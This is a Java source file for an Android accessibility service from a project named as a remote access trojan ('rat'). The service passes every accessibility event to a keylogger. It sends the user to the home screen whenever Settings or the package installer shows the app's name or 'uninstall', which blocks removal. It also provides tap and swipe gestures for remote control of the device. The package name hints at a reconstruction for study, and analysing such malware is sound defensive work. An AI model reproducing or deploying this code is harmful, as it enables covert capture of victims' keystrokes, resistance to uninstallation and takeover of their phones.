package com.reconstruction.rat.services;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.graphics.Path;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import com.reconstruction.rat.collectors.Keylogger;
import com.reconstruction.rat.util.Logx;

public class AccessibilityBridge extends AccessibilityService {

    private static volatile AccessibilityBridge instance;

    private final Keylogger keylogger = new Keylogger();

    public static AccessibilityBridge get() {
        return instance;
    }

    @Override
    public void onServiceConnected() {
        instance = this;
        Logx.d("accessibility connected");
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) {
            return;
        }
        keylogger.onEvent(event);

        try {
            CharSequence pkg = event.getPackageName();
            if (pkg != null && ("com.android.settings".contentEquals(pkg)
                    || "com.google.android.packageinstaller".contentEquals(pkg))) {
                AccessibilityNodeInfo root = getRootInActiveWindow();
                if (root != null) {
                    String text = flatten(root);
                    if (text.contains(getPackageName()) || text.toLowerCase().contains("uninstall")) {
                        performGlobalAction(GLOBAL_ACTION_HOME);
                    }
                }
            }
        } catch (Exception ignored) {
        }
    }

    @Override
    public void onInterrupt() {
    }

    public boolean tap(float x, float y) {
        Path path = new Path();
        path.moveTo(x, y);
        GestureDescription gesture = new GestureDescription.Builder()
                .addStroke(new GestureDescription.StrokeDescription(path, 0, 50))
                .build();
        return dispatchGesture(gesture, null, null);
    }

    public boolean swipe(float x1, float y1, float x2, float y2, long duration) {
        Path path = new Path();
        path.moveTo(x1, y1);
        path.lineTo(x2, y2);
        GestureDescription gesture = new GestureDescription.Builder()
                .addStroke(new GestureDescription.StrokeDescription(path, 0, duration))
                .build();
        return dispatchGesture(gesture, null, null);
    }

    public Keylogger keylogger() {
        return keylogger;
    }

    private String flatten(AccessibilityNodeInfo node) {
        if (node == null) {
            return "";
        }
        StringBuilder sb = new StringBuilder();
        CharSequence text = node.getText();
        if (text != null) {
            sb.append(text).append(' ');
        }
        CharSequence desc = node.getContentDescription();
        if (desc != null) {
            sb.append(desc).append(' ');
        }
        for (int i = 0; i < node.getChildCount(); i++) {
            sb.append(flatten(node.getChild(i)));
        }
        return sb.toString();
    }
}
